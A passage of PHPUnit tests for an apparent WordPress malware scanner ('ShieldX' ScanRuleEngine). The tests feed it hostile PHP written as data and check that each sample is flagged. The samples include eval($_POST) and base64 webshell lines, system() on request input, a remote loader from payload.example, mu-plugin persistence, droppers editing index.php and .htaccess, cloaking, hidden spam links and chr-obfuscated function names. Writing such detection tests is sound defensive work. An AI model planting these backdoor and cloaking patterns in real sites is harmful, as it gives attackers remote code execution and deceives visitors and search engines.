            self::assertSame(['wp-content/uploads/a.php'], $repository->rescan);
            // A recheck in the dashboard accepts only a complete result.
            $stream = (new ScanRuleEngine())->evaluateFileStreamProgress(['path' => 'wp-content/uploads/a.php', 'content_stream_path' => $path]);
            self::assertFalse($stream['complete']);
            $GLOBALS['shieldx_slow_engine'] = false;
            $stream = (new ScanRuleEngine())->evaluateFileStreamProgress(['path' => 'wp-content/uploads/a.php', 'content_stream_path' => $path]);
            self::assertTrue($stream['complete']);
        } finally {
            foreach (new \RecursiveIteratorIterator(new \RecursiveDirectoryIterator($root, \FilesystemIterator::SKIP_DOTS), \RecursiveIteratorIterator::CHILD_FIRST) as $item) {
                $item->isDir() ? rmdir((string) $item) : unlink((string) $item);
            }
            rmdir($root);
        }
    }

    /** @return array<int,string> */
    private function commandRules(string $code): array
    {
        return array_column((new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/plugins/example/a.php', 'contents' => $code]), 'rule_id');
    }

    public function testMaliciousCronRegistrationCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/scheduler.php',
            'contents' => '<?php wp_schedule_event(time(), "hourly", "cron_aabbccddeeff"); add_action("cron_aabbccddeeff", function () { eval($_POST["payload"]); });',
        ]);

        self::assertContains('SX-SCAN-MALWARE-009', array_column($issues, 'rule_id'));
    }

    public function testBoundedSuspiciousCronHookNameCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/scheduler.php',
            'contents' => '<?php wp_schedule_event(time(), "hourly", "malware");',
        ]);

        self::assertContains('SX-SCAN-MALWARE-009', array_column($issues, 'rule_id'));
    }

    public function testSuspiciousCronHookNameOutsideBoundedCallDoesNotCreateIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/scheduler.php',
            'contents' => '<?php wp_schedule_event(time(), "hourly", "example_cleanup", ["note" => "' . str_repeat('x', 161) . ' malware"]);',
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-009', array_column($issues, 'rule_id'));
    }

    public function testLegitimatePluginCronAndHttpApiDoesNotCreateMaliciousCronIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/scheduler.php',
            'contents' => '<?php wp_schedule_event(time(), "daily", "example_daily_cleanup"); add_action("example_daily_cleanup", ["Example_Cleanup", "run"]); $response = wp_remote_get("https://api.wordpress.org/plugins/info/1.2/");',
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-009', array_column($issues, 'rule_id'));
        self::assertNotContains('SX-SCAN-MALWARE-010', array_column($issues, 'rule_id'));
    }

    public function testRemoteLoaderCreatesCriticalIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/loader.php',
            'contents' => '<?php $code = file_get_contents("https://payload.example/cache.txt"); eval($code);',
        ]);

        self::assertContains('SX-SCAN-MALWARE-010', array_column($issues, 'rule_id'));
    }

    public function testVariableFunctionExecutionCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/router.php',
            'contents' => '<?php $fn = $_REQUEST["action"]; $fn($_REQUEST["payload"]);',
        ]);

        self::assertContains('SX-SCAN-MALWARE-011', array_column($issues, 'rule_id'));
    }

    public function testSuspiciousMuPluginPersistenceCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/mu-plugins/cache-loader.php',
            'contents' => '<?php add_action("init", function () { eval(base64_decode($_POST["x"])); });',
        ]);

        self::assertContains('SX-SCAN-PERSISTENCE-001', array_column($issues, 'rule_id'));
    }

    public function testTrustedWordPressCompatibilityFileDoesNotCreateObfuscationIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-includes/class-snoopy.php',
            'contents' => '<?php echo chr(65).chr(66).chr(67).chr(68).chr(69).chr(70).chr(71).chr(72);',
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-003', array_column($issues, 'rule_id'));
    }

    public function testRetiredFalsePositivePathsAreListedForCleanup(): void
    {
        $paths = (new ScanRuleEngine())->retiredFalsePositivePaths();

        self::assertContains('wp-includes/js/plupload/wp-plupload.js', $paths);
        self::assertContains('wp-includes/class-snoopy.php', $paths);
    }

    public function testPublicDisclosureFilesCreateLowIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'readme.html',
            'contents' => '<html>WordPress</html>',
        ]);

        self::assertSame('SX-SCAN-DISCLOSURE-001', $issues[0]['rule_id']);
        self::assertSame('low', $issues[0]['severity']);
    }

    public function testCleanFileDoesNotCreateIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/themes/site/style.css',
            'contents' => 'body { color: #111; }',
        ]);

        self::assertSame([], $issues);
    }

    public function testScanFilesAggregatesIssueCounts(): void
    {
        $result = (new ScanRuleEngine())->scanFiles([
            ['path' => 'license.txt', 'contents' => 'license'],
            ['path' => 'wp-content/themes/site/style.css', 'contents' => 'body {}'],
        ]);

        self::assertSame(2, $result['files_total']);
        self::assertSame(2, $result['files_scanned']);
        self::assertCount(1, $result['issues']);
        self::assertSame(ScanRuleEngine::ENGINE_VERSION, $result['engine_version']);
    }

    public function testExpiredStreamDeadlineStillAdvancesOneBoundedChunk(): void
    {
        $path = tempnam(sys_get_temp_dir(), 'shieldx-stream-');
        self::assertIsString($path);
        file_put_contents($path, str_repeat(' ', 800000));
        $file = ['path' => 'wp-content/plugins/example/large.php', 'content_stream_path' => $path];
        $engine = new ScanRuleEngine();

        try {
            $offset = 0;
            for ($batch = 0; $batch < 5; $batch++) {
                $result = $engine->evaluateFileStreamProgress($file, microtime(true) - 1, $offset);
                self::assertGreaterThan($offset, $result['next_offset']);
                self::assertLessThanOrEqual(262144, $result['next_offset'] - $offset);
                $offset = $result['next_offset'];
                if ($result['complete']) {
                    break;
                }
            }
            self::assertTrue($result['complete']);
            self::assertSame(800000, $offset);
        } finally {
            unlink($path);
        }
    }

    /** @return array<int,string> Rule number and first letter of the severity, for the three rules of issue 1363. */
    private function issue1363Findings(string $code): array
    {
        $issues = (new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/plugins/example/inc.php', 'contents' => '<?php ' . $code]);
        $found = array_map(static function (array $issue): string {
            return substr($issue['rule_id'], -3) . $issue['severity'][0];
        }, $issues);

        return array_values(array_intersect($found, ['003m', '006h', '006m', '007h', '007m']));
    }

    public function testIssue1363RealSpamCloakingAndHiddenCodeKeepTheirSeverity(): void
    {
        $bot = 'preg_match("/googlebot|bingbot/i", $_SERVER["HTTP_USER_AGENT"])';
        $track = 'function trk(){ if(' . $bot . ') return; update_option("hits",(int)get_option("hits")+1); } add_action("init","trk"); ';
        $foot = 'add_action("wp_footer","f"); function f(){ ';
        $door = 'include(__DIR__."/doorway.php"); ';
        $chr = static function (string $text): string {
            return implode('.', array_map(static function (string $letter): string {
                return 'chr(' . ord($letter) . ')';
            }, str_split($text)));
        };
        $bytes = '$z=[' . implode(',', array_fill(0, 8, 'chr(1)')) . '];';
        $samples = [
            '007h' => [
                'hidden attribute with a value' => 'if(' . $bot . ') return; echo(""); echo "<p hidden=\"hidden\">replica watches</p>";',
                'browsers and crawlers in one check' => 'if(preg_match("/chrome|firefox|crawler/i",$_SERVER["HTTP_USER_AGENT"])) return; echo("page only for some");',
                'page for crawlers' => 'if(' . $bot . '){ ' . $door . 'exit; }',
                'page for people' => 'if(!' . $bot . '){ ' . $door . '}',
                'people leave' => 'if(!' . $bot . ') return; ' . $door,
                'people leave after a comparison' => 'if(stripos($_SERVER["HTTP_USER_AGENT"],"googlebot")===false) return; ' . $door,
                'first position' => 'if(stripos($_SERVER["HTTP_USER_AGENT"],"googlebot")===0){ ' . $door . '}',
                'helper' => 'function k(){ return ' . $bot . '; } if(k()){ ' . $door . '}',
                'turned helper' => 'function k(){ return ' . $bot . '; } if(!k()) return; ' . $door,
                'helper as a callback' => 'function isb($b){ return ' . $bot . '; } $r=array_map("isb",["a"]); if($r[0]){ ' . $door . '}',
                'result in a variable' => '$b=' . $bot . '; if($b){ ' . $door . '}',
                'result in a property' => 'class A{ public $b; function a(){ $this->b=' . $bot . '; } function c(){ if($this->b){ ' . $door . '} } }',
                'list of names' => '$bots=["googlebot","slurp"]; foreach($bots as $b){ if(stripos($_SERVER["HTTP_USER_AGENT"],$b)!==false){ ' . $door . '} }',
                'function in the check' => 'function g(){ ' . $door . 'return 1; } if(' . $bot . ' && g()) return;',
                'exit with text' => 'if(' . $bot . '){ exit($h); } echo("");',
                'returned content' => 'function f($c){ if(' . $bot . ') return $c.get_option("s"); return $c; } add_filter("the_content","f"); echo("");',
                'crawlers leave before a redirect' => 'if(' . $bot . ') return; wp_redirect("https://spam.example/");',
                'split header' => 'if(' . $bot . ') return; header("Loc"."ation: https://spam.example/");',
                'stored text for people' => 'if(' . $bot . ') return; echo(get_option("footer_js"));',
                'dropper' => '$code=\'<?php if (strpos($_SERVER["HTTP_USER_AGENT"], "googlebot") !== false) { include("cache.html"); exit; } ?>\'; $f=ABSPATH."index.php"; file_put_contents($f,$code.file_get_contents($f));',
                'htaccess writer' => '$ip=$_SERVER["REMOTE_ADDR"]; $r="RewriteCond %{HTTP_USER_AGENT} (googlebot|bingbot) [NC]"; file_put_contents(ABSPATH.".htaccess",$r.file_get_contents(ABSPATH.".htaccess"));',
                'printed script' => '$ip=$_SERVER["REMOTE_ADDR"]; echo("<script>if(!/googlebot/i.test(navigator.userAgent)){location.href=atob(\'aHR0cHM6Ly9zcGFt\');}</script>");',
                'counter and script' => $track . 'add_action("wp_footer",function(){ echo("<script>go();</script>"); });',
                'counter and remote text' => $track . 'add_action("wp_footer",function(){ echo(wp_remote_retrieve_body(wp_remote_get("https://spam.example/links.txt"))); });',
                'counter and hidden redirect' => $track . 'add_action("template_redirect",function(){ wp_redirect(base64_decode("aHR0cHM6Ly9zcGFt")); exit; });',
                'counter and hidden link' => $track . 'add_action("wp_footer",function(){ echo("<div style=\'display:none\'><a href=\'https://spam.example/\'>x</a></div>"); });',
                'counter and stored address' => $track . 'add_action("template_redirect",function(){ header("Location: ".get_option("m_url")); exit; });',
                'counter and dynamic call' => $track . '$f=get_option("f"); $f(1); echo("");',
                'counter and other file' => $track . 'include("wp-cache.html");',
                'check in a magic method' => 'class A{ function __toString(){ return (string) ' . $bot . '; } } if((string)(new A)){ ' . $door . '}',
                'counter and template' => $track . 'get_template_part("doorway"); echo("");',
                'stored text in a variable' => 'if(' . $bot . ') return; $code = get_option("wp_footer_code"); echo($code);',
                'stored text in an array' => 'if(' . $bot . ') return; $o=get_option("wp_cfg"); echo($o["code"]);',
                'stored text in a constant' => 'if(' . $bot . ') return; define("CODE",get_option("wp_cfg")); echo(CODE);',
                'returned stored text in a variable' => $track . 'echo(""); add_filter("the_content",function($c){ $x=get_transient("s"); return $c.$x; });',
                'database text' => 'if(' . $bot . ') return; echo($wpdb->get_var("select v from x"));',
                'translated variable' => 'if(' . $bot . ') return; echo(__($code));',
                'own escape function' => $track . 'function esc_html($x){ return $x; } echo(esc_html($code));',
                'short echo' => $track . 'echo(""); ?><b><?= $code ?></b>',
                'split script' => 'if(' . $bot . ') return; echo("<scr"."ipt>go()</scr"."ipt>");',
                'script in Unicode escapes' => 'if(' . $bot . ') return; echo("\u{3c}scr\u{69}pt src=\u{2f}\u{2f}spam.example/a.js\u{3e}");',
                'script in character codes' => 'if(' . $bot . ') return; echo(""); printf("%cscr%cpt src=%c%cspam.example/a.js%c",60,105,47,47,62);',
                'redirect through a function name' => 'if(' . $bot . ') return; echo(""); array_map("header",["Refresh: 0;url=".get_option("u")]);',
                'people leave with is_bool' => 'if(is_bool(strpos(strtolower($_SERVER["HTTP_USER_AGENT"]),"googlebot"))) return; echo("page");',
                'people leave with empty' => 'if(empty(strpos($_SERVER["HTTP_USER_AGENT"],"googlebot"))) return; echo("page");',
                'people leave with an empty text' => 'if(strpos($_SERVER["HTTP_USER_AGENT"],"googlebot")=="") return; echo("page");',
                'people leave with a turned expression' => 'if(preg_match("/^(?!.*googlebot)/i",$_SERVER["HTTP_USER_AGENT"])) return; echo("page");',
                'people leave with a skipped name' => 'if(preg_match("/googlebot(*SKIP)(*FAIL)|./i",$_SERVER["HTTP_USER_AGENT"])) return; echo("page");',
                'people leave with a list' => 'if([1,0][' . $bot . ']) return; echo("page");',
                'is_bool around a helper' => 'function k(){ return ' . $bot . '; } if(is_bool(k())) return; echo("page");',
                'helper that is false for crawlers' => 'function people(){ if(' . $bot . ') return false; return true; } if(people()) return; echo("page");',
                'helper that is empty for crawlers' => 'function people(){ if(' . $bot . ') return; return true; } if(people()) return; echo("page");',
                'helper with a turned answer' => 'function people(){ return !' . $bot . '; } if(people()) return; echo("page");',
                'helper with a turned comparison' => 'function people(){ return stripos($_SERVER["HTTP_USER_AGENT"],"googlebot")===false; } if(people()) return; echo("page");',
                'helper with a changed value' => 'function people(){ $u=$_SERVER["HTTP_USER_AGENT"]; if(' . $bot . ') $u=""; if($u) return true; return false; } if(people()) return; echo("page");',
                'script in parts' => 'if(' . $bot . ') return; echo(""); echo "<","scr","ipt src=/","/spam.example/a.js><","/script>";',
                'people leave with the names in a variable' => '$n="googlebot|bingbot"; if(preg_match("/^(?!.*(?:$n))/i",$_SERVER["HTTP_USER_AGENT"])) return; echo("page");',
                'people leave with a split expression' => 'if(preg_match("/^(?"."!.*googlebot)/i",$_SERVER["HTTP_USER_AGENT"])) return; echo("page");',
                'other file' => 'if(' . $bot . ') return; echo(""); virtual("/door.html");',
                'text of another file' => 'if(' . $bot . ') return; echo(""); add_filter("the_content",function($c){ $s=new SplFileObject(__DIR__."/l.txt"); return $c.$s->fread(999); });',
                'image event' => 'if(' . $bot . ') return; echo("<img src=x onerror=go()>");',
            ],
            '006h' => [
                'spam word' => $foot . 'echo "cheap viagra"; }',
                'spam word in a comment' => '/* casino */ ' . $foot . 'echo ""; }',
                'outside link' => $foot . 'echo "<a href=\"http://spam.example/\">play slots</a>"; }',
                'link without scheme' => $foot . 'echo \'<a href="//spam.example">replica watches</a>\'; }',
                'address in a variable' => $foot . '$u=get_option("zx"); echo "<a href=\"$u\">Free slots</a>"; }',
                'address in entities' => $foot . 'echo \'<a href="&#104;ttps:&#47;&#47;spam.example">Free slots</a>\'; }',
                'stored links' => '$slots=get_option("sl"); add_action("wp_footer","f"); function f(){ global $slots; foreach($slots as $s) { echo "<a href=\"".$s[0]."\">".$s[1]."</a>"; } }',
                'stored text' => 'add_filter("the_content","f"); function f($c){ return $c."<div id=\"slots\">".get_option("slots_html")."</div>"; }',
                'hidden text' => $foot . 'echo "<div style=\"position:absolute;left:-9999px\">replica rolex slots</div>"; }',
                'one-pixel box' => $foot . 'echo "<div style=\"overflow:hidden;height:1px;width:1px\">replica rolex slots essay</div>"; }',
                'stored text in a variable' => $foot . '$x=get_option("slots"); echo $x; }',
                'stored post' => $foot . '$slots=get_post(5); echo $slots->post_content; }',
                'link decoded by a script' => $foot . 'echo "<script>document.write(atob(\'PGEgaHJlZj0i\'))</script><b>replica rolex</b>"; }',
                'link from character codes in a script' => $foot . 'echo "<script>document.write(String.fromCharCode(60,97))</script> replica"; }',
                'link in an added script' => $foot . 'wp_add_inline_script("jquery", "document.body.append(unescape(\'%3Ca\'))"); echo "replica"; }',
                'outside script by option' => $foot . 'wp_enqueue_script("slots", get_option("u")); }',
                'link in Unicode escapes' => $foot . 'echo "\u{3c}a hr\u{65}f=\u{2f}\u{2f}spam.example\u{3e}replica rolex"; }',
                'other file' => $foot . 'echo "<!-- slots -->"; include __DIR__ . "/links.html"; }',
                'global text' => $foot . 'global $links; echo "replica " . $links; }',
                'text of the visitor' => $foot . 'echo "replica" . $_COOKIE["x"]; }',
                'loaded file' => 'add_filter("the_content","f"); function f($c){ return $c . "slots" . simplexml_load_file("a.xml"); }',
                'hidden attribute' => $foot . 'echo "<p hidden>cheap replica bags</p>"; }',
                'script module by option' => $foot . 'wp_enqueue_script_module("slots", get_option("u")); }',
                'script tag by option' => $foot . 'wp_print_script_tag(["src"=>get_option("u"),"id"=>"slots"]); }',
                'inline script tag by option' => $foot . 'wp_print_inline_script_tag(get_option("slots")); }',
                'script list by option' => $foot . 'wp_scripts()->add("slots",get_option("u")); }',
                'script by a stored constant' => 'define("SLOTS_URL",get_option("u")); ' . $foot . 'wp_enqueue_script("slots", SLOTS_URL."a.js"); }',
                'link in parts with commas' => $foot . 'echo "<","a hr","ef=ht","tps:/","/spam.example>replica<","/a>"; }',
                'link in several parts' => 'add_filter("the_content","f"); function f($c){ $h="<"; $h.="a hr"; $h.="ef=/"; $h.="/spam.example>replica"; return $c.$h; }',
                'link in a list' => 'add_filter("the_content","f"); function f($c){ return $c.implode("",["<a"," hr","ef=/","/spam.example>replica"]); }',
                'link with replaced signs' => 'add_filter("the_content","f"); function f($c){ return $c.str_replace("@","","<@a hr@ef=/@/spam.example>replica"); }',
                'link from numbered character codes' => 'add_filter("the_content","f"); function f($c){ return $c.sprintf(\'%1$ca hr%2$cf=%3$c%3$cspam.example>replica\',60,101,47); }',
                'link by another decoder' => 'add_filter("the_content","f"); function f($c){ return $c."replica".mb_convert_encoding("PGEgaHJl","UTF-8","BASE64"); }',
                'hidden block with a class' => $foot . 'echo "<div style=\"display:none\" class=\"slots\"><a href=\"//spam.example/\">pills</a></div>"; }',
            ],
            '003m' => [
                'decoder in a page script' => $bytes . '?><script>eval(atob("abc"))</script>',
                'decoder in a printed script' => $bytes . 'echo "<script>eval(atob(\'abc\'))</script>";',
                'image event' => 'echo "<img src=x onerror=".' . $chr('"\'"\'"\'"\'') . ';',
                'called name' => '$f=' . $chr('pack_abc') . '; $f($x);',
                'letters with an and mask' => '$m="\x7f"; echo (chr(188)&$m).(chr(243)&$m).(chr(227)&$m).(chr(242)&$m).(chr(233)&$m).(chr(240)&$m).(chr(244)&$m).(chr(190)&$m);',
                'letters with an or mask' => '$n="xxxxxx"; echo ($n|chr(19)).($n|chr(3)).($n|chr(18)).($n|chr(9)).($n|chr(16)).($n|chr(20)).($n|chr(1)).($n|chr(2));',
                'letters only' => 'wp_create_user(' . $chr('sysadmin1') . ',"p","a@b.test");',
                'one letter' => $bytes . '$f=chr(115)."ystem"; $f($x);',
                'numbers above 255' => $bytes . '$f=chr(371).chr(377); $f($x);',
                'other notation' => $bytes . '$f=chr(0x73).chr(0x79).chr(0x73).chr(0x74); $x=1;',
                'inverted bytes' => '$f=~(' . $chr(~'passthru') . '); $f($x);',
                'array element' => $bytes . '$q["f"]="x"; $q["f"]($x);',
                'property' => $bytes . '($this->f)($x);',
                'callback' => $bytes . 'array_map($f,[$x]);',
                'hook' => $bytes . 'add_action("init",$f);',
                'decoder' => $bytes . '$f=urldecode($g);',
                'include' => $bytes . 'include $f;',
                'forward_static_call' => $bytes . 'class A{ static function r($f,$x){ forward_static_call($f,$x); } }',
                'array_find' => $bytes . 'array_find([$x],$f);',
                'method that takes a callback' => $bytes . '$d->createFunction("a",$f);',
                'own function' => $bytes . 'map_deep($x,$f);',
                'hook list' => $bytes . '$wp_filter["init"][10]["x"]=["function"=>$f];',
                'template' => $bytes . 'load_template($t);',
                'constructor' => $bytes . 'new Runner($f);',
                'comment in the call' => $bytes . '$f=chr/**/(115)."ystem";',
                'tag' => 'echo chr(60)."script src=".chr(34).chr(47).chr(47)."x.test/a.js".chr(34).chr(62).chr(60).chr(47)."script".chr(62);',
                'address' => 'header("Location: http".chr(58).chr(47).chr(47)."x.test".chr(47).chr(1).chr(1).chr(1).chr(1));',
            ],
        ];
        foreach ($samples as $expected => $codes) {
            foreach ($codes as $name => $code) {
                self::assertContains($expected, $this->issue1363Findings($code), $name);
            }
        }
    }

    public function testIssue1363OrdinaryBookingStatisticsAndPdfCodeIsNoHighMalware(): void
    {
        $ua = '$ua = isset($_SERVER["HTTP_USER_AGENT"]) ? sanitize_text_field(wp_unslash($_SERVER["HTTP_USER_AGENT"])) : ""; ';
        $samples = [
            'booking comment' => [[], "// Load the free slots.\nadd_action('wp_footer', 'show_times'); function show_times() { echo '<div>'; }"],
            'booking' => [['006m'], 'add_action("wp_footer", "f"); function f() { echo "<ul class=\"slots\"></ul><a href=\"" . esc_url(admin_url("admin.php?page=booking")) . "\">Free slots</a>"; }'],
            'booking with its own script' => [['006m'], 'add_action("wp_footer", "f"); function f() { wp_enqueue_script("slots", plugins_url("slots.js", __FILE__), ["jquery"], "1.0", true); echo "<ul class=\"slots\"></ul>"; }'],
            'course' => [['006m'], 'add_filter("the_content", "f"); function f($c) { $types = ["essay" => __("Essay question")]; return $c . "<textarea name=\"essay\"></textarea>"; }'],
            'visitor counter' => [['007m'], 'require_once("class-counter.php"); function hit() { ' . $ua . 'if (preg_match("/googlebot|crawler|spider/i", $ua)) { return; } update_option("hits", (int) get_option("hits") + 1); } add_action("wp", "hit");'],
            'counter with a helper' => [['007m'], 'require_once(__DIR__ . "/a.php"); function is_b() { return (bool) preg_match("~crawler|spider~i", $_SERVER["HTTP_USER_AGENT"] ?? ""); } function hit() { if (is_admin() || is_b() || !is_singular()) return; update_option("hits", 1); }'],
            'statistics class' => [['007m'], 'class Hits { private $bots = array("googlebot", "slurp"); private function is_bot($ua) { foreach ($this->bots as $bot) { if (stripos($ua, $bot) !== false) { return true; } } return false; }'
                . ' public function track() { ' . $ua . 'if ($ua === "" || $this->is_bot($ua)) { return; } global $wpdb; $wpdb->insert("{$wpdb->prefix}hits", ["ua" => $ua]); } public function page() { echo("<h1>Stats</h1>"); } }'],
            'statistics page' => [['007m'], 'function hit() { if (preg_match("/googlebot/i", $_SERVER["HTTP_USER_AGENT"])) return; update_option("hits", 1); } function page() { global $wpdb; echo("<table>");'
                . ' foreach ($wpdb->get_results("select * from hits") as $row) { echo "<tr><td>" . esc_html($row->page) . "</td><td>" . (int) $row->hits . "</td></tr>"; } }'],
            'pdf function' => [[], 'if (!defined("ABSPATH")) { exit; } function line($s) { return str_pad($s, 8, chr(0)) . chr(13) . chr(10); } $a = ["%" . chr(226) . chr(227) . chr(207) . chr(211), "tab" => chr(9), "nl" => chr(10)];'],
            'pdf' => [[], '$pdf = "%PDF-1.7\n%" . chr(226) . chr(227) . chr(207) . chr(211); $a = [chr(9), chr(10), chr(13), chr(32)]; $b = str_pad($x, 8, chr(0));'],
        ];
        foreach ($samples as $name => [$expected, $code]) {
            self::assertSame($expected, $this->issue1363Findings($code), $name);
        }
    }

    public function testIssue1363AWeakFindingKeepsItsIdentityAndAsksForACheck(): void
    {
        $code = '<?php echo(""); if (preg_match("/googlebot/i", $_SERVER["HTTP_USER_AGENT"])) ';
        $findings = [];
        foreach (['return;', 'include("a.html");'] as $end) {
            $issues = (new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/plugins/example/inc.php', 'contents' => $code . $end]);
            self::assertSame(['SX-SCAN-MALWARE-007'], array_column($issues, 'rule_id'));
            $findings[] = $issues[0];
        }
        self::assertSame(['medium', 'high'], array_column($findings, 'severity'));
        self::assertStringContainsString('Compare the file with the original plugin', $findings[0]['description']);
        foreach (['threat_id', 'type', 'affected_path', 'evidence'] as $key) {
            self::assertSame($findings[1][$key], $findings[0][$key]);
        }
    }

    public function testIssue1363APartOfALargeSpamFileIsStillReported(): void
    {
        $code = '<?php add_action("wp_footer","f"); function f(){ $w="replica rolex watches"; /* ' . str_repeat('lorem ipsum dolor ', 20000) . ' */ echo "<a href=\"http://spam.example/\">$w</a>"; }';
        $path = (string) tempnam(sys_get_temp_dir(), 'shieldx-large-');
        file_put_contents($path, $code);
        $result = (new ScanRuleEngine())->evaluateFileStreamProgress(ScanFile::payload(['path' => 'wp-content/plugins/example/inc.php', 'size' => strlen($code)], $path, ''));
        unlink($path);
        self::assertContains('SX-SCAN-MALWARE-006', array_column($result['issues'], 'rule_id'));
    }

    public function testIssue1363LongWordsDoNotSlowTheScan(): void
    {
        // Processor time of this test, so other programs on a busy computer cannot make it fail.
        $cpuTime = static function (): float {
            $usage = getrusage();
            return $usage['ru_utime.tv_sec'] + $usage['ru_utime.tv_usec'] / 1000000 + $usage['ru_stime.tv_sec'] + $usage['ru_stime.tv_usec'] / 1000000;
        };
        $code = '<?php echo(""); if (preg_match("/googlebot/i", $_SERVER["HTTP_USER_AGENT"])) return; $slots; add_action("wp_footer","f"); wp_';
        foreach (['a_', 'script', 'get_', 'redirect', '}', 'function a(){', ' if(', 'gz', 'define(', '<?=', ')', ']', '(]', '[)', '08 ', '0_8,', '"\u{z}",', '"\u{z}$a",', '[08)', "<<<A\n \tA;\n", "<<<A\n\${", "<<<A\n{\$a[", '"$a[ "]', '0777777777777777777777778 '] as $part) {
            $started = $cpuTime();
            (new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/plugins/example/inc.php', 'contents' => $code . str_repeat($part, (int) (250000 / strlen($part)))]);
            self::assertLessThan(2.0, $cpuTime() - $started, $part);
        }
        // The other checks that read PHP code.
        foreach (['$z=[' . str_repeat('chr(10),', 9) . '];', 'add_action("wp_footer","f"); $slots; ', '$x="`id`"; $y=`$z`; '] as $start) {
            foreach (['08 ', '"\u{z}",', ')', "<<<A\n \tA;\n", "<<<A\n\${", '"$a[ "]'] as $part) {
                $started = $cpuTime();
                (new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/plugins/example/inc.php', 'contents' => '<?php ' . $start . str_repeat($part, (int) (250000 / strlen($part)))]);
                self::assertLessThan(2.0, $cpuTime() - $started, $start . $part);
            }
        }
        // The cost is only in the last part of the file, or in blocks that never end.
        $late = $code . '$z=[' . str_repeat('chr(10),', 9) . '];';
        foreach (['late' => str_pad($late, 251000) . str_repeat(')', 11000), 'open blocks' => $code . str_repeat('function a(){', 6000) . str_repeat('{}', 80000), 'nested blocks' => $code . str_repeat('function a(){', 6000) . str_repeat('{}', 50000) . str_repeat('}', 6000), 'open checks' => $code . str_repeat('if(a(', 20000) . str_repeat('()', 40000)] as $name => $contents) {
            $started = $cpuTime();
            (new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/plugins/example/inc.php', 'contents' => $contents]);
            self::assertLessThan(3.0, $cpuTime() - $started, $name);
        }
        // Brackets with a partner first, and a mismatch that only the reader can see.
        foreach ([str_repeat('()', 9000) . str_repeat(')', 9000), "?>don't<?php " . str_repeat('[', 9000) . '(' . str_repeat(']', 9000), '$x->a="b.exec(c)"; $_POST["cmd"]; ' . str_repeat(')', 19000)] as $number => $part) {
            $started = $cpuTime();
            (new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/plugins/example/inc.php', 'contents' => $code . $part]);
            self::assertLessThan(2.0, $cpuTime() - $started, 'brackets ' . $number);
        }
        // A large file without errors is read completely, so its comment does not become a finding.
        $large = "// Load the free slots.\nadd_action('wp_footer', 'show_times'); function show_times() { echo '<div>'; }\n" . str_repeat('$a = [f("08", \'\\u{z}\', "\u{1f600}{$b["x"]}")];' . "\n", 2000);
        self::assertSame([], $this->issue1363Findings($large));
    }

    public function testIssue1360OwnFilesGiveNoMalwareFindingsButAChangedOneDoes(): void
    {
        $root = dirname(__DIR__, 2);
        $engine = new ScanRuleEngine();
        $checked = 0;
        foreach (['src/plugin' => 'wp-content/plugins/xerotact-shield-x-security', 'src/mu-plugin' => 'wp-content/mu-plugins', 'docker/extensions-plugin' => 'wp-content/plugins/xerotact-shield-x-extensions'] as $folder => $installed) {
            if (!is_dir($root . '/' . $folder)) {
                continue;
            }
            foreach (new \RecursiveIteratorIterator(new \RecursiveDirectoryIterator($root . '/' . $folder, \FilesystemIterator::SKIP_DOTS)) as $file) {
                $path = str_replace('\\', '/', (string) $file);
                if (strpos($path, '/node_modules/') !== false || !preg_match('~\.(?:php|inc|js|tpl|html|css|sh)$~i', $path)) {
                    continue;
                }
                $relative = $installed . substr($path, strlen($root . '/' . $folder));
                $result = $engine->evaluateFileStreamProgress(ScanFile::payload(['path' => $relative, 'size' => filesize($path)], $path, ''));
                self::assertSame([], array_column($result['issues'], 'rule_id'), $relative);
                ++$checked;
            }
        }
        self::assertGreaterThan(200, $checked);

        $code = "\nif (isset(\$_POST['x'])) { system(\$_POST['x']); eval(base64_decode(\$_POST['y'])); }\n";
        foreach (['addons/shieldx-scheduler/includes/SchedulerPlugin.php', 'addons/shieldx-scheduler/includes/ShellCommand.php', 'includes/Security/MinimalWaf.php', 'includes/Scanner/ScanRuleEngine.php'] as $file) {
            $copy = tempnam(sys_get_temp_dir(), 'shieldx-own-');
            file_put_contents($copy, file_get_contents($root . '/src/plugin/' . $file) . $code);
            $result = $engine->evaluateFileStreamProgress(ScanFile::payload(['path' => 'wp-content/plugins/xerotact-shield-x-security/' . $file, 'size' => filesize($copy)], $copy, '') + ['embedded_php' => true]);
            unlink($copy);
            $rules = array_column($result['issues'], 'rule_id');
            self::assertContains('SX-SCAN-MALWARE-001', $rules, $file);
            self::assertContains('SX-SCAN-MALWARE-002', $rules, $file);
        }
    }

    public function testMissingStreamCannotCompleteInspection(): void
    {
        $file = ['path' => 'example.php', 'content_stream_path' => __DIR__ . '/missing-stream'];
        $result = (new ScanRuleEngine())->evaluateFileStreamProgress($file);
        self::assertFalse($result['complete']);
        self::assertTrue($result['read_failed']);
    }

    public function testStreamResumeDetectsSignatureAcrossTheByteCursor(): void
    {
        $path = tempnam(sys_get_temp_dir(), 'shieldx-stream-');
        self::assertIsString($path);
        $signature = '<?php eval(base64_decode($_POST["x"]));';
        file_put_contents($path, str_repeat(' ', 262144 - 15) . $signature . str_repeat(' ', 262144));
        $file = ['path' => 'wp-content/plugins/example/large.php', 'content_stream_path' => $path];
